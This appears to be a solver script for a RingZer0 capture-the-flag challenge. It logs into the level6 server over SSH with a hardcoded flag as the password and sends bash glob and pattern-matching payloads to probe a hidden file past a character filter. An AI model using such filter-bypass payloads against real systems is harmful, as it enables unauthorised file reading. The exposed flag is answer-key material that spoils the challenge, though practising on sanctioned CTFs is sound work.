#!/usr/bin/env python3
import os
import string
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def read_until(chan, markers, timeout=5.0):
    end = time.time() + timeout
    data = []
    while time.time() < end:
        while chan.recv_ready():
            data.append(chan.recv(8192).decode("utf-8", "replace"))
            text = "".join(data)
            if any(m in text for m in markers):
                return text
        time.sleep(0.05)
    return "".join(data)


def connect():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=200, height=80)
    banner = read_until(chan, ["Your input:"], 8.0)
    return client, chan, banner


def run(chan, payload):
    chan.sendall(payload + "\n")
    out = read_until(chan, ["Your input:"], 8.0)
    return "Exit status: 0" in out, "Restricted characters has been used" in out, out


def main():
    nonce = os.environ.get("VERIFY_NONCE", "l6-oracle")
    print(f"NONCE={nonce}")
    client, chan, banner = connect()
    print("BANNER_START")
    print(banner.replace("\r", ""), end="")
    print("BANNER_END")

    tests = [
        "[[ a == a ]]",
        "[[ a == z ]]",
        "[[ -a /???/??????/???????? ]]",
        "[[ -f /???/??????/???????? ]]",
        "[[ -s /???/??????/???????? ]]",
        "[[ $(</???/??????/????????) == [E-G][K-M][@-B][F-H]-* ]]",
        "a=$(</???/??????/????????) [[ ${a:0:1} == [E-G] ]]",
    ]
    for payload in tests:
        ok, blocked, out = run(chan, payload)
        print(f"TEST {payload!r} OK={ok} BLOCKED={blocked} OUT={out.replace(chr(13), '').replace(chr(10), '|')[:500]}")

    chan.close()
    client.close()
    print(f"NONCE_ECHO={nonce}")


if __name__ == "__main__":
    main()
